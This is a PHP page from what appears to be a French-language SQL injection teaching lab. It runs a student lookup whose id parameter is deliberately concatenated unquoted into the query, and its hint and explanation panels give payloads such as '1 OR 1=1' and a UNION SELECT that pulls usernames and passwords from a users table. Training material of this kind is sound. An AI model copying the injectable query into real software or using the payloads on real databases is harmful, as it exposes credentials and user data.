<?php
require_once __DIR__ . '/../src/Database.php';
$pdo = Database::getConnection();

$id = $_GET['id'] ?? '';
$students = [];
$sql = '';
$error = '';

if (isset($_GET['id']) && $id !== '') {
    try {
        $sql = "SELECT DISTINCT * FROM students WHERE id = $id";
        $students = $pdo->query($sql)->fetchAll();
    } catch (PDOException $e) {
        $error = $e->getMessage();
    }
}
require_once __DIR__ . '/../src/Layout.php';
Layout::renderHeader("Activité 02 — SQLi numérique", "Recherche d'un étudiant par identifiant", "vuln", "GET ?id=", "student.php");
?>
<section class="card vuln-card">
        <h2>Recherche d'un étudiant — Version vulnérable</h2>
        <?php
        $hintPayloads = json_encode([
            ['label' => 'Afficher tous les étudiants (WHERE toujours vrai)', 'value' => '1 OR 1=1'],
            ['label' => 'Extraire les comptes depuis la table users (4 colonnes)', 'value' => "-1 UNION SELECT id, username, password, 'users' FROM users"],
        ], JSON_UNESCAPED_UNICODE);
        $explainItems = json_encode([
            [
                'title' => '1) Afficher tous les enregistrements',
                'code' => '1 OR 1=1',
                'detail' => "• Requête générée : SELECT * FROM students WHERE id = 1 OR 1=1\n• « 1 » sélectionne l'étudiant d'id 1.\n• « OR 1=1 » ajoute une condition toujours vraie : comme A OR TRUE = TRUE, MySQL retourne toute la table students au lieu d'un seul étudiant."
            ],
            [
                'title' => '2) Exfiltrer une autre table via UNION',
                'code' => "-1 UNION SELECT id, username, password, 'users' FROM users",
                'detail' => "• Requête générée : SELECT * FROM students WHERE id = -1 UNION SELECT id, username, password, 'users' FROM users\n• « -1 » ne correspond à aucun étudiant (masque la table students).\n• « UNION SELECT » fusionne les résultats d'une autre table. Comme students a 4 colonnes (id, name, email, department), on doit fournir exactement 4 colonnes depuis users (avec la chaîne fixe 'users' en 4e position)."
            ],
        ], JSON_UNESCAPED_UNICODE);
        ?>
        <button class="hint-button" type="button"
                data-hint-title="Indice — Injection numérique"
                data-hint-target="#id"
                data-hint="Le paramètre id est concaténé directement sans guillemets. Essayez : 1 OR 1=1 ou -1 UNION SELECT id, username, password, 'users' FROM users"
                data-hint-payloads="<?= htmlspecialchars($hintPayloads, ENT_QUOTES, 'UTF-8') ?>">
            Indice
        </button>
        <form method="GET">
            <label for="id">Identifiant de l'étudiant</label>
            <input type="text" id="id" name="id" value="<?= htmlspecialchars($id) ?>" placeholder="Exemple : 1 ou 1 OR 1=1">
            <button type="submit">Rechercher</button>
        </form>
        <?php if ($sql !== ''): ?>
            <h3>Requête SQL exécutée</h3>
            <pre><?= htmlspecialchars($sql) ?></pre>
        <?php endif; ?>
        <?php if ($error !== ''): ?>
            <div class="message error"><?= htmlspecialchars($error) ?></div>
        <?php endif; ?>
        <?php if (isset($_GET['id']) && $id !== '' && $error === ''): ?>
            <h3>Résultats (<?= count($students) ?>)</h3>
            <?php foreach ($students as $student): ?>
                <div class="student-result">
                    <h3><?= htmlspecialchars($student['name']) ?></h3>
                    <p>Email : <?= htmlspecialchars($student['email']) ?></p>
                    <p>Département : <?= htmlspecialchars($student['department']) ?></p>
                </div>
            <?php endforeach; ?>
        <?php endif; ?>
        <div class="explain-actions">
            <button class="explain-button" type="button"
                    data-explain-title="Explication — Injection numérique"
                    data-explain-heading="Analyse de la faille et des payloads"
                    data-explain-summary="Pourquoi c'est vulnérable :&#10;Dans student_vuln.php, la variable $_GET['id'] est injectée directement dans la requête SQL :&#10;$sql = &quot;SELECT * FROM students WHERE id = $id&quot;;&#10;Comme il n'y a ni validation de type entier, ni requête préparée, ni guillemets autour de $id, tout opérateur SQL saisi (OR, UNION...) est exécuté comme du code SQL."
                    data-explain-items="<?= htmlspecialchars($explainItems, ENT_QUOTES, 'UTF-8') ?>">
                Explication
            </button>
        </div>
        <?php Layout::renderFooter(true); ?>


